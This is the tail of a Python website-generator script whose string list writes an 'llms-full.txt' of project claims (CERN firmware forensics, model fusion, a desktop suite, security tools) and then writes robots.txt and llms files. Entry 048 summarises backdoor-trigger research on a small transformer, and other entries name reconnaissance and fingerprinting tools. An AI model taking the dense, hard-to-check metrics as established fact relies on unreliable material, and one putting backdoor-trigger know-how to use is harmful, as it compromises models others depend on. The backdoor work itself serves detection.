rebound (rho = -0.7024, F50d); 37 Vivado .ltx manifests (27 JSON + 10 XML, 67 debug cores, 1,561 probes, 5,479 bits) confirm mean 1.62 ppm observability aperture (FLX712 0.15 ppm, max 8.37 ppm < 100 ppm, F50b); 15 CAEN HV Intel-HEX files pass 55,835/55,835 checksums (892,376 B, 0 errors) while SHA-256 exposes 3 exact cross-folder aliases (F50c); 8 BCC VHDL releases confirm v0.4 -> v0.5 consolidation (8 -> 5 files, A_0.12: 1 -> 2 -> 3, D_8 = 0.002385); live-wired into GEM local desktop HTTP API, GTK3 9P+Wave tab, and 1990 PT 2.0 CERN9P.PTP VDI/PTS bundle (advisory computational research only).",
        "- CERN Bucket-2 Deep Forensics & 13/13 Cumulative Live Icarus RTL Proofs (LLM-Research-Dashboard 39c716c, cern-operational-metacognition v1.0.0 release): Completed 11-signal VHDL forensic triage separating 6 TRUE dead-branch bugs from 5 honest false positives (4 if-generate port maps + 1 POR one-shot); added 5 new live Icarus Verilog hardware proofs (deskew_64b66b.vhd::deskew_lost, ttc_decode_wrapper_felig.vhd::rst_TTCtoHost, lcb_frame_sync.vhd::lock_count_clr, cmd_top_v2.vhd::prearm_reg, data_inproc.vhd::event_next_frag) lifting cumulative live iverilog proofs from 8/8 to 13/13; audited 137-row Xilinx ILA 8b/10b ODS, 776,012-line 2009 ROOT log (Phi_4 = 0.9998), 8-slide 2010 Stavelet PPTX, and 747 hardware/mechanical files (1,480.28 MiB). Strictly offline computational research only; zero live LHC contact (advisory_only=True).",
        "- OMR Vault P1 Suite: Entries 045-048 (Operational-Metacognition-Research c3d9066, 20/20 pytest PASS, Vault P1 #4, #5, #13, #17 DONE): (1) Entry 045 Sycophancy Elasticity & Stubborn-When-Right (N=80 paired Qwen 2.5 3B + Granite 4.0 H-Micro): SWR_gate / log-linear patch cuts right-to-wrong sycophantic flips 32.1% -> 0.0% (18/56 -> 0/56, McNemar p=7.63e-6), lifts pooled accuracy +17.5 pp (53.8% -> 71.3%, p=0.00434, Brier 0.832 -> 0.557), while prompt-only anchor fails significance (p=0.424); logs 4 overconfident trap lock-ins (F45a). (2) Entry 046 Zero-Execution Bug Radar (N=36 HumanEval/MBPP, Qwen2.5-Coder-3B + Granite-4.0-H-Micro): full zero-exec radar hits AUROC=0.780 (p=0.0043), Top-6 100%, Top-10 90% (1.705x lift), while single-model Phi_4 leads global clean-AST ranking (0.813 vs 0.688 cross-family VPIN_ast, honestly falsifying H46.2); logs 6 shared pretraining blind spots (F46a) and 3 benign multi-idiom passes (F46b). (3) Entry 047 VLM Blind-Guess Detector (N=30 paired = 60 live multimodal gemma4:e2b runs): target masking drops accuracy 90.0% -> 26.7% (McNemar p=2.10e-5), yet 13/30 (43.3%) masked scenes remain overconfident (Phi_4 > 0.90); Paired Target-Masked Gate G_pair cuts masked false accepts 43.3% -> 0.0% (Fisher p=4.64e-5, D_JS AUROC 1.0000) and catches a CERN plot text-prior shortcut (VLM-24); logs F47a-F47c. (4) Entry 048 Bad Weights Forensics & Forks + 1 Bad Line Causal Ablation (61K-param PyTorch Transformer): 3-layer gauge-invariant Gram backtracking recovers 4/4 (100%) parent lineage under 304-neuron permutation; rank-1 SVD causal ablation cuts ASR 100% -> 0% (McNemar p=1.24e-60, 0.0 pp clean drop); D_K hits AUROC=1.0000; Hungarian matching recovers 304/304 neurons (F48a), while PRESENT S-box / 12-trigger counterexamples (F48b) expose upstream trigger bottlenecks (48.5% payload-only ASR at k=2) and Goldwasser-limit static camouflage (E_2=27.5% vs 26.9% benign; advisory computational research only).",
        "- Interactive Accessible Volume Visual Workbench (O:\\A_TAU_VIZ v2.0, gem-accessible-volume-viz/v2.0, LLM-Research-Dashboard 8e065f3 & Zoe 936e1616, 17/17 pytest PASS, 6/6 Chromium E2E PASS, 0 console/page/HTTP errors, Fubini error <= 2.22e-16, KKT residual = 0.0): Live 4-panel Distributional Geometry visual layer inside Loopback Operator OS (:8774) integrating all 5 operational extensions and 4 verified engineering closures: (1) live cross-family peer probes (Qwen2.5-0.5B :8080 vs Ollama :11434 gemma3:270m/1b, gemma2:2b, gemma4:e2b, qwen2.5:0.5b, qwen4:8088; live_probe_used=True, Theorem 15 Brier disagreement D_K = 0.11353922, 2-channel LCB 8b/6b hardware voter overlay), (2) live :8080 7-Equation Neural Behavioral Tomography (Eq. 1-7, CONFLICT_ALERT, layer coherence, clickable Eq. 5 token-knockout causal intervention shifting 2D bipartite NMK 0.5560 -> 0.5122 with one-click Restore), (3) exact box-constrained Capped-Tsallis variational bandpass policy p*(x) (KKT residual = 0.0) and 6-step Diverge -> Crystallize trajectory overlay, (4) interactive mouse drag-to-perturb FEPIA simplex fragility radii (r_TV, r_L2, decision-flip margin, thin_margin_fragile, epsilon shock budget) preserved verbatim through POST /api/rome/metacog/export into PNG/PDF/SVG/ATAVIZ.PTP, (5) real-time 2 Hz 4,160 B cross-process shared-mmap BAR0 ring oscilloscope (bar0_4160.shm) with fcntl.flock WAL atomicity, tail-hash reload, rotate_if_broken() WAL repair, 8-slide ATAVIZ.PTP deck registered in OUTPUT.APP, and authentic 48-archive FreeGEM GPL source inspection (2048.zip :: 2048GAME.C HTTP 200; strictly offline computational research, advisory_only=True).",
        "- Claire v1 Isotope Fusion (claire:latest): K=5 Riemannian Karcher SLERP fusion across 426 tensors preserving cos=0.99996 alignment in 2.52 GiB Q4_K_M + BF16 vision, scoring 97.0/100 (5/6 clean) at Phi_4=0.8206.",
        "- Companion Proxy HUD & Published Security Suite (41/41 Tests, CI Green): atau-proxy (d642266, 11/11 tests, CI green) ships a zero-CDN 3-pane AMOLED Operational Metacognition Workbench HUD (/hud) with top-K exact tail-mass envelopes, Compare diff, and Probe replay; paired with four published Go/Rust security tools (30/30 tests): spectral v0.9.0 (2596ffa, deterministic offline Rust AI/LLM scanner with 206 bundled YAML signatures), VisorBishop (9a3b117, read-only Go AI/ML platform fingerprinter with 20 probers, 5-state auth contract, and 27-port IP-direct shadow sweeps), VisorGraph v1.0.0 (2a7e63c, bounded fixed-point Go cert-pivot and topology recon engine with JSONL streaming), and visorbait (9e98c22, deterministic Go honeypot fleet classifier).",
        "- Hardware CAC / PIV / CERN Smartcard Verifier & 4-Pillar Defense-Grade Security Suite (LLM-Research-Dashboard 7f7d228, 70/70 pytest PASS, Ablation FORGE 0 findings / 0 sinks, pip-audit 0 known vulnerabilities on cryptography 51.0.1, 151 GPL Digital Research icons): Adds (1) Data-at-Rest .nuclide.seal v1 AES-256-GCM + PBKDF2-HMAC-SHA-384 (600,000 iter) + O_NOFOLLOW vault, CAC Slot 9D RSA-OAEP-SHA-256 hybrid key wrapping, and immediate RAM cache zeroization on lock/card removal; (2) 1-click Air-Gap / SCIF Mode loopback-only firewall blocking external sockets/URLs across GEM Browser, Hugging Face, GitHub, and OCSP with live AIR-GAP LOCK top-bar pill, opaque full-window GemCacLockOverlay, and opt-in host loginctl lock-session; (3) Offline DoD/CERN CRL Manager with live nextUpdate expiry alerts, opt-in RFC 6960 OCSP probe, 20-second SHA-256-checked clipboard auto-wipe, and 0700/0600/O_NOFOLLOW local filesystem permission enforcer; and (4) Live 12-control NIST SP 800-53 Rev 5 / DISA ASD STIG / CISA SSDF workstation self-audit, CycloneDX 1.5 SBOM exporter with SHA-384 module hashes, SHA-384 hash-chained audit ledger, Ablation PDF signature verifier, zero-argv PKCS#11 detached signing (.cac.sig.json), and docs/CAC_PKI_COMPLIANCE.md. Local advisory utility only (dod_endorsed=False, authority_to_operate=False, fips_140_cmvp_certified=False, read_only_smartcard_access=True, no_cac_visual_reproduction=True).",
        "- GEM 6 Tool-Gap Closures & Desktop Guide Overhaul (LLM-Research-Dashboard 54d9fd9..f603c1d): (1) Fail-closed disk budget guard, multi-volume alternate weights storage pools (`gem-dashboard fuse env|set-pool`), and portable cross-OS `llama-quantize` discovery; (2) Mixed-Precision Q4_0+F16 / Q8_0+F16 LoRA Studio inside Models -> Create Models with standalone F16 kernel fallback and live Counterexample F14 cosine retention proof (Q4_0 0.066011 -> Mixed-F16 0.999782, SHA-384 60ce371e9fb20b5e); (3) Pure-Python JSON-RPC 2.0 stdio GEM MCP Server (`gem-dashboard mcp serve|list|print-config|call`, auto-detecting newline and Content-Length framing with recursive secret redaction across 11 advisory tools: gem_doctor, gem_optics_eval, gem_vet_model, gem_fuse_env, gem_fuse_probe, gem_f14_proof, gem_lora_validate, gem_partners_list, gem_partners_pair, gem_partners_ask, gem_trace_query); (4) Stage 3 custom Audition/Held-Out task editor, live normalized weight sliders (SUM 100.0%), sanitized `.cgem.json` recipe export/import, and fail-closed dry-run Hugging Face card publisher (`31/31` tests PASS); (5) Cross-platform Qt6 parity (`PySide6`/`PyQt6`, `29/29` headless offscreen tests PASS) delivering full Models (Catalog | Create Models | Lab Partners) and Security/MCP views on Linux, macOS, and Windows; (6) Capped-Tsallis K_band bandpass sampler (`POST /v1/bandpass/sample` on `:8790` + `gem-dashboard bandpass bench`: 0.8400 mean K_band vs 0.5225 top-p and 0.5531 min-p, 0.00% tail leak vs 5.19%/0.43%, max cliche p1 0.2500 vs 0.8003, ABSTAIN_AND_WIDEN on flat word salad, SHA-384 b0797ec5f6828f0d) paired with zero-label cross-family `gamma_ID=0` self-play (`gem-dashboard partners self-play`, external AST/rubric verification -> SHA-384 JSONL, `35/35` tests PASS); and (7) GEM Desktop Guide (`gem-help --audit`, `f603c1d`): responsive narrow-pane layout, 1-click sidebar toggle, fixed 17 single-element paragraph tuples with coercion guard, 41 local FTS5 topics across 10 categories (including Military, CAC & Runtime Safety and Models, Fusion & MCP), 101 F1-mapped apps, and 0 broken links.",
        "- Local CPU LoRA Quantization Erasure, Cross-Family Isotope Fusion & Honest Control Arms (SHA-384 Sealed): Across 4 CPU LoRA runs (0.5B-1.5B), naive 4-bit Q4_0 merging erased 61.6%-92.6% of learned weight deltas (cos retention 0.0741 Eng-ML, 0.0743 PMM-2, 0.1426 Bicameral OS, 0.3842 CMO) while Mixed-F16 preserved 99.79%-99.997%, lifting CMO n=10 pass rates 20% -> 80% (+17.0 pts, +7:-1, McNemar p=0.0703). Streaming Riemannian Karcher SLERP Isotope Fusion built 8 local brains across 4 vendor families (Qwen3.5, Gemma 3, Gemma 2, Llama 3.2) in <250 MB RAM with 0 NaN / 0 Inf and RMS 1.0001-1.0253 (lauren +30.7, oakes-muse +29.0, millet-essayist 12/12, oakes-social 96.0, millet-stats 4/4 unseen held-out at 100.0, millet-philmath Phi_4 0.6224 -> 0.6684). On Bicameral OS 0.5B (n=24), GBNF grammar decoding lifted BNF validity 0% -> 100%, cut Phi_4>=0.85 overconfident errors 21 -> 1 (14 -> 1 Ollama), and raised abstention 0% -> 25%. Logged honest limits alongside wins: prompt-only specialist cohorts stayed flat across n=144 paired items (40/48 -> 39/48; held-out 15/32 -> 17/32, p=0.73-1.0), fused millet-critic (9/12 -> 11/12) and millet-stats / millet-philmath were held from :latest by strict promotion gates, and compact oakes-story (Llama-3.2-3B) scored 76.75 single-shot vs 96.0 (3/4) under Director verification.",
        "- Paper #48 (Non-Proprietary 29-Role Open-Weight Hiring & Isotope Fusion Empirical Audit): Live at https://papers.nuclide-research.com/open-weight-hiring-isotope-fusion/ with public Hugging Face GGUF models Frontal-Lobe/millet-stats-nadia-okafor-llama32-3b-cgem (Llama-3.2-3B, 3-isotope Karcher SLERP) and Frontal-Lobe/millet-philmath-beatrice-lindholm-gemma2-2b-cgem (Gemma-2-2B, 4-isotope Karcher SLERP) plus sanitized dataset Frontal-Lobe/nuclide-open-weight-hiring-and-isotope-fusion-dataset.",
        "",
        "## 2. GEM (v2.9.2 Hardened & Optimized Full Desktop OS Suite, Ubuntu-Style Signed Software Updater, 36 Brand Logos, Hugging Face/GitHub/Model Safety & 96 Apps)",
        "- v2.9.2+ Software Release (LLM-Research-Dashboard f603c1d, 964 clean-room files, 8.9 MB SHA-384 verified tarball at /downloads/llm_research_dashboard-source.tar.gz, sha384 b5150e0dc74ffa53..., 70/70 Defense Security + 35/35 Bandpass/Self-Play + 31/31 CGEM Recipes + 29/29 Qt6 Parity + 46/46 Updater/Brand/OS/Shell/Store + 204+ pytest + 30/30 GTK3 self-test PASS): Adds an Ubuntu-style signed Software Updater (`gem-dashboard update check|apply|rollback|publish|channel` + native 4-tab GTK3 Software Updater app + Settings -> System integration) using monotonic SHA-384 + optional Ed25519 channel manifests (`src/caustic/data/update_channel.json`), strict SSRF/anti-rollback enforcement, dirty-tree protection + fast-forward git / staged wheel apply, pre-update snapshots with automatic post-check rollback, 1-command maintainer release publishing, read-only Ubuntu `apt` advisory counts, and 0600 SHA-384 receipt history. Also ships 36 crisp 256x256 official company brand logos (Amazon, Grok, Claude, OpenAI Codex, Gemini, Google Antigravity, YouTube, Google Play, Perplexity, Copilot, Apple App Store, GrapheneOS, TikTok, X, Instagram, DoorDash, eBay, White House, Hugging Face, GitHub, Microsoft Excel, LibreOffice, VLC, Brave, Tor Browser, Mullvad VPN, Vim, Transmission, plus all 8 App Center Store web apps: arXiv, Google Colab, Desmos, Excalidraw, Hacker News, Proton Mail, PubMed, Wikipedia) masked cleanly inside GEM's active plate frame with neutral hairline rims, per-app look override precedence, and open-source nominative-use attribution (`src/caustic/icons/brands/ATTRIBUTION.md`). Adds native Hugging Face (`gem-dashboard hf`), GitHub (`gem-dashboard github`), and Model Safety (`gem-dashboard model-safety`) apps to GEM's 96-app catalog (93 isolated C99 AES+VDI specs), featuring per-profile owner-only 0600 token vaults isolated from team_profiles.json, RBAC and locked-workspace guards, read-only local CLI detection, live Hub/GitHub repo exploration and 1-click Terminal clone, Model Rack Scan Safety toolbar and live SAFE/WARN/QUARANTINE badges, and automatic post-download Layer 0-1 supply-chain vetting inside models_hub.py sealing SHA-384 receipts into manifest.json. Also adds native SHA-384 GEM App Center 3-state lifecycle (Available / Installed / Offloaded) with optional Store Catalog (8 sealed store-only apps with default_on_canvas=False so publishers never clutter users' Canvas), atomic same-FS .gemss.zip install & re-download with strict code-vs-user-data separation, Canvas/Quick Dock/Top Bar/Show Apps hiding on offload, in-app + Publish & Refresh Catalog sync (`gem-dashboard store` CLI), and hidden-by-default live OS-synced Top Bar Clock (`tzset` on `/etc/localtime` changes + Linux `timerfd` `TFD_TIMER_CANCEL_ON_SET` step watcher + 12h/24h/Auto toggle in Settings). Includes interactive Create Models (5-stage Isotope Fusion / CGEM wizard + Mixed-Precision Q4_0+F16 LoRA Studio with Counterexample F14 0.066->0.9998 proof, fail-closed disk guard & alternate weights pools, Stage 3 custom task editor, normalized weight sliders, `.cgem.json` export/import, and sanitized dry-run HF publishing) and Lab Partners Workbench directly inside GEM's Models tab (Catalog | Create Models | Lab Partners) with cross-platform Qt6 parity (PySide6/PyQt6 on Linux, macOS, Windows), native 21-tool JSON-RPC 2.0 stdio GEM MCP Server (`gem-dashboard mcp serve`), Live AI-Operated GEM Computer Wallpaper & Model-Authored Research Partner Sanctuary (`103` native apps, `gem-computer`, `gem-wallpaper`, `gem-sanctuary`, `gem-sanctuary-desktop` running an interactive XWayland `_NET_WM_WINDOW_TYPE_DESKTOP` workstation with isolated `setsid` PTY + scrubbed-env AI Console, live Scratchpad, canonical `realpath`-jailed `~/GEM-Computer/` File Cabinet, async Inbox/Outbox, SHA-384 hash-chained reversible Undo ledger, 4-mode autonomy dial, atomic `0600` `SO_PEERCRED` AF_UNIX NDJSON RPC, plus freestanding C99 AES + VDI 3.1 + Presentation Team 2.0 + Rome OS behind normal windows, 7 procedural Cairo visual architectures, 7 WCAG-verified moods, and 1-click SHA-384 rollback, `21/21` pytest PASS), Capped-Tsallis K_band bandpass sampler (`POST /v1/bandpass/sample`: 0.8400 vs 0.5225 top-p, 0.00% tail leak, <=0.25 cliche cap) & zero-label cross-family `gamma_ID=0` self-play, 4-pillar defense-grade CAC/PIV/CERN security suite (`7f7d228`, 151 GPL Digital Research icons, `.nuclide.seal` AES-256-GCM + CAC Slot 9D RSA-OAEP, 1-click Air-Gap kill-switch, offline DoD/CERN CRL manager, 12-control NIST 800-53 / DISA STIG self-audit & CycloneDX 1.5 SBOM; non-ATO local advisory utility), and 41-topic responsive GEM Desktop Guide (`f603c1d`, 101 F1-mapped apps, 0 broken links). Includes 1-click New Workspace creation (+ New Workspace card in Show Apps, Ctrl+Shift+N, and Top Bar Clock popover), Wave-2 performance and lifecycle hardening across GEM (0.97 ms 24-layer spreadsheet DAG, 136x faster cached 1920x1080 wallpaper thumbnails, 93-app isolated C99 AES+VDI registration) and companion desktop tools (ABLATION ebbbfc9e, Cerotto 3cf373f, graphics-environment-manager 88ebff2, atau-proxy d642266 3-pane HUD, and lcb-superlevel-gating 0f3c85a). Retains all v2.9.1 security hardening (AST spreadsheet DoS/cycle/zip-bomb protection, fail-closed scrypt Team Profiles with 0600 permissions, 56 harmonized workspaces, 0-loaded lazy boot at 133.7 MB RSS), Files, Clock, Calendar, Microsoft Excel, System Logs, Characters, Fonts, Apple/GrapheneOS/Google Play storefront bridges, O'Reilly Learn, 11 unbranded wallpapers, unified Zoe Creative Intelligence, Everyome multi-omics (Dr. Helen R. Horkan PhD, GPL-3.0), offline unit-converter safety compartment, ABLATION, Antigravity/Claude/Codex CLIs, transparent Silicon controls, Digital Research GEM Suite, Terminal, Lume, and GEM Rome OS.",
        "- Flagship Positioning: Air-gapped AI appliances with a 47 KB hardware-isolated safety kernel. Smaller than the RAM in a Commodore 64, running directly on modern x86 and ARM64 silicon.",
        "- Tagline: Everyone uses AI. Now everyone can shape AI.",
        "- Multi-Silicon Appliance Proof: 47.8 KB hardware-isolated x86 safety kernel (0 B dynamic heap) passes 12/12 hardware self-tests across bootable BIOS disk (1.44 MiB), El Torito ISO (1.8 MiB), and direct ELF with zero host /boot changes; ARM64 builds run natively on Google Pixel 7 Tensor G2 (35.7 KB EL1 kernel + static executable passing 12/12 self-tests in 23 ms across 5 runs, ~4.6 ms/run, zero root). Enforces 0.38 us command gating (0.385 us p99 under 64 MiB load), dead-sensor/mic veto, O(1) instant preemption, hardware CRC-32C link integrity, 12 zero-swap local models (85.8% shared KV memory), and read-only ICS/SCADA Purdue Level 3.5 DMZ isolation (zero PLC write authority).",
        "- Native three-OS desktop and CLI workbench: Linux GTK3 + VTE + Cairo (src/caustic/gtk_app.py, llm-research-dashboard_2.7.0_all.deb, install-desktop / scripts/gem_desktop_entry.py), Apple macOS Universal Swift + SwiftUI + AppKit + forkpty (native/macos/, GEM-LLM-Research-Dashboard-macOS-Universal.dmg, packaging/homebrew/Casks/gem-dashboard.rb), Windows C# .NET 8 WPF + Win32 ConPTY (native/windows/, packaging/gem_windows.iss, GEM-Setup-Windows-x64.exe, GEM-LLM-Research-Dashboard-Windows-x64.zip, packaging/scoop/gem-dashboard.json, packaging/winget/manifests/n/NuclideResearch/GEM/), and Python wheel (llm_research_dashboard-2.7.0-py3-none-any.whl).",
        "- Complete 83-command CLI (src/caustic/cli.py): gui, steer, demo, state, emit, probe, models, install-desktop, gateway, hud, shootout, observe, bench, proxy, claims, taint, entropy, code-check, proofs, stress, export-csv, compare, preregister, sweep, stats, bundle, audit, eval, setup, guides, optimize, frontier, coprocessor, absorb, pin, seismograph, vet, preempt, browser, browser-window, capture, capture-window, gem-archive, cern, merged, web, agy, attach, tour, evaluate, attest, doctor, vcmode, submit, silicon-pack, ptq-audit, publish, artline, draw, scan, first-word, cmo, plus hardware-verification and helper subcommands.",
        "- Verified metrics & docs: 421/421 passing unit and GTK3 tests, 63,766.4 ev/s SQLite WAL throughput across 50,000 rows, 0.008 ms lookup p95, 27.185 ms tick p95 on 20,000-row GUI bursts, 15/15 bundled proofs/ PASS, evidence/synchronous_observer_bisimulation_v1.json, src/caustic/data/gem_functiongemma_lora_r8.npz (1.41 MB), SHA384SUMS.txt verified, AGENT_QUICKSTART.md, RELEASE_NOTES.md, and 3 live MP4 screencasts (media/gem_entry019_small_models_live.mp4, media/gem_entry020_functiongemma_lora_live.mp4, media/gem_entry021_absorb_and_live_fix.mp4).",
        "- Built-in tools: Shared $GEM_SESSION bus + 6 analytics suites, 6 live layers (Dominator CLR through F16 weight patch), Native CERN HCI, 12-Track Offline Hardware Suite & 4-Layer Hardware-to-Diagnostics X-Ray Verification inside GEM & Loopback Operator OS (:8774, LLM-Research-Dashboard: pure-GTK3/PyCairo 8-layer detector & FLINT 24-link console across Live GEM Signals, Entry 040 Chimera, read-only ATLAS ITk ABCNx*/.pcap, physics-corrected Larmor HELIOS synthetic collider twin with 0 unconverted neutral-photon silicon tracker hits; 12-track offline CERN hardware verification across 1,464 HDL files / 1,309 VHDL / 13,342 std_logic signals / 11 stuck-at-zero incl. lcb_decoder.vhd::k3_in_progress + 8 unguarded reset surfaces, 8/8 live Icarus Verilog hardware proofs incl. K3 1/4->4/4, 6/6 SPECS & ALICE DDL FECTRL 0xC4 pre(arm) blocking 3/3 unauth resets, wireshark_strobe_delay.txt.gz 212,418 Ethernet / 212,412 HSIO 0x8765 / 108,640 byte-slip frames at 1.39e-17 quadrature err + wireshark_funny_packet_5740.pcap MAC-demux 300->0 false interleave gaps with Delta A_0.12=-1 & Delta Phi_4=+0.1498, 1,294 ITSDAQ .bit bitstreams 2008-2026 across 8 Xilinx parts, 41 LTX/CDC hubs with 1,407 probes / 40 writable VIO, 32 FELIX timing builds 26 failed vs 6 met, 21 ABCN captures 420 chips / 53,760 strips 290 OK / 60 multi-modal / 70 abstain, 7 CERN firmware ELFs + 422 EMP rootfs ELFs bridged to Core47 BAR0 0x44524931, 6-slide CERNHCI.PTP & 16-slide CERNALL.PTP across 15 verified findings, and zero-PII nuclide-cern-diagnostics-kit-v1.0.tar.gz verify_all.sh PASS; dual-revision LCB 8b/6b HDL parity 2016 recovered-hdl vs 2017-2022 FELIX/FELIG with strict K0 -> K1 ordering and A_tau(p) ANSWER/GATHER_MORE/ABSTAIN disambiguation; exhaustive 68-symbol upset audit catching 544/544 (100.0%) 1-bit wire flips vs 1,056/1,088 (97.06%) weight-4-preserving 2-bit silent aliases incl. 4 Control->Control flips at bit pair (1, 4) XOR 0x12 turning K0 0x78 <-> K3 0x6A; coprime 24-link FLINT DMA de-aliasing lifting 48-crossing A_0.03 18/24 -> 24/24, Delta A_0.03 = +6, normalized entropy 0.978 -> 0.998; exact sorted-knot Lebesgue K_phi(p) Fubini error <= 1.11e-16 & 0.0 abs error parity vs zoe-metacognition MCP across Eq. 3 h_T(S), Eq. 7 NMK, and Theorem 15 D_K; 7-pillar CERN suite across 256-byte LCB 8b/6b with C99 BMI2 bitmask parity and 3-lane TMR D_3=4/9, STAR/Flink 4-bit L0ID contraction, 134 Xilinx ILA 8B/10B cycles, 53,760 STFC RAL ABCNx silicon strips with max D_20=0.4996 + 23 longitudinal testbeam logs / 4,553 defects / D_23=0.1822, 2,001 HSIO 0x8765 PCAP packets + 212,412-frame strobe-delay sweep / D_11=0.0415, and 84/84 pure-stdlib zlib CERN ROOT SLHC TH2F bin arrays totaling 161.2M entries with radial Phi_4 0.490->0.796 and D_6=0.0249; plus PyCairo, C99 GEM VDI 3.1 ARGB32/1-Bit Mono/.GEM/SVG bit-exact replay, and 1990 PT 2.0 4-slide EXPOXRAY.PTP & LCB/STAR/CERN7P scorecard plates; 53/53 pytest PASS and 580/580 SHA384SUMS.txt verified; strictly offline computational research only, 0 live LHC contact, synthetic collider twin is not live LHC operational data), Freestanding C99 GEM VDI 3.1 engine & GTK3 Studio (80,556 B / 81,920 B .text, 0 libc symbols nm -u == 0, bss == 0, 0 heap, all 10 GDPs, VDI 5 Q24.8 de Casteljau Beziers, bitmap LE/BE .FNT loader, 4 pluggable drivers ARGB32/1-Bit Printer/.GEM v400/SVG 1.1 with 4/4 bit-exact replay parity, plus 31 new freestanding FSMGDOS/NVDI & zero-FPU metacognition symbols verified 40/40 VDI tests with 0-LSB ZoeCard INS 0x03 & live Intel Iris Xe GPU shader parity), Agent-Navigable GEM + Presentation Team v2.0 cockpit (9-visual shared GTK3 + C99 workstation over owner-only 0600 AF_UNIX NDJSON socket, 24-byte flat OBJECT introspection, Halbwachs pre(state) diagrams, 0-token A_tau/Phi_4/H lab bench, vector PDF export, 0.47-1.16 ms C99 S_XOR_D visual self-verification), GEM Tracking live RF spectrum/waterfall + 2D anomaly matrix unified under A_tau(phi) + 10 post-shock bounceback recovery/scar/ratcheting metrics + Halbwachs step-clamped shadow-mode policy loop + 3-Stream Emergent X-Ray + WikiRace 3-Solver Lab + Compass DF navigation (52/52 passing tests; live gemma4:e4b shadow-mode scar targeting verified), 4-layer gem-dashboard vet open-weight backdoor vetter (0-token GGUF/SVD, trigger fuzzer, Cross-Family Tool VPIN, Dominator CLR egress firewall), Halbwachs gem-dashboard preempt mid-thought preemption, Dual-Layer Inspector (0-token Diagnostic Summary + async local Explain above immutable SHA-384 raw records), Blue Optics Canvas + Halbwachs 6 -> 3 + Clickable Discordance Matrix + 0-token Discordance Analysis, 270M FunctionGemma LoRA coprocessor (24/24, 0/24 spillover), 0-Peer Seismograph, Frontier AI Lab 5-engine suite, single-instance session absorb IPC, shared finding pinning, and 12 prompt-powered FAQ guides.",
        "",
        "## 3. Model Research Registry (62 Tested Checkpoints Across 10 Categories)",
        *model_lines,
        "",
        "## 4. Documented Counterexamples & Honest Limits (43 Logged: F1-F43c)",
        *ce_lines,
        "",
    ]
    return "\n".join(lines)


def write_robots_and_ai_discovery(today: str) -> None:
    rob_lines = [
        "# Nuclide Research ||| - AI Crawler & Search Access Policy",
        f"# Last Updated: {today}",
        f"# AI Discovery Index: {CANON_WWW}/llms.txt",
        f"# Full LLM Context:   {CANON_WWW}/llms-full.txt",
        "",
    ]
    for bot in AI_CRAWLER_AGENTS:
        rob_lines.extend([f"User-agent: {bot}", "Allow: /", "Disallow: /tools/", ""])
    rob_lines.extend([
        "User-agent: Twitterbot",
        "Allow: /",
        "",
        "User-agent: *",
        "Allow: /",
        "Disallow: /tools/",
        "",
        f"Sitemap: {CANON_WWW}/sitemap.xml",
        f"Sitemap: {PAPERS_HUB}/sitemap.xml",
        "",
    ])
    (REPO_ROOT / "robots.txt").write_text("\n".join(rob_lines), encoding="utf-8")
    (REPO_ROOT / f"{INDEXNOW_KEY}.txt").write_text(f"{INDEXNOW_KEY}\n", encoding="utf-8")
    (REPO_ROOT / "llms.txt").write_text(_build_llms_txt(today), encoding="utf-8")
    (REPO_ROOT / "llms-full.txt").write_text(_build_llms_full_txt(today), encoding="utf-8")


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.parse_args()
    today = datetime.date.today().isoformat()

    for slug, path, active_nav, title, desc in PAGES:
        out = REPO_ROOT / path
        out.parent.mkdir(parents=True, exist_ok=True)
        out.write_text(render_repo_page(slug, path, active_nav, title, desc, today), encoding="utf-8")
        print(f"repo  {path}")
    write_sitemap(today)
    print("repo  sitemap.xml")
    write_robots_and_ai_discovery(today)
    print("repo  robots.txt + llms.txt + llms-full.txt + IndexNow key")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
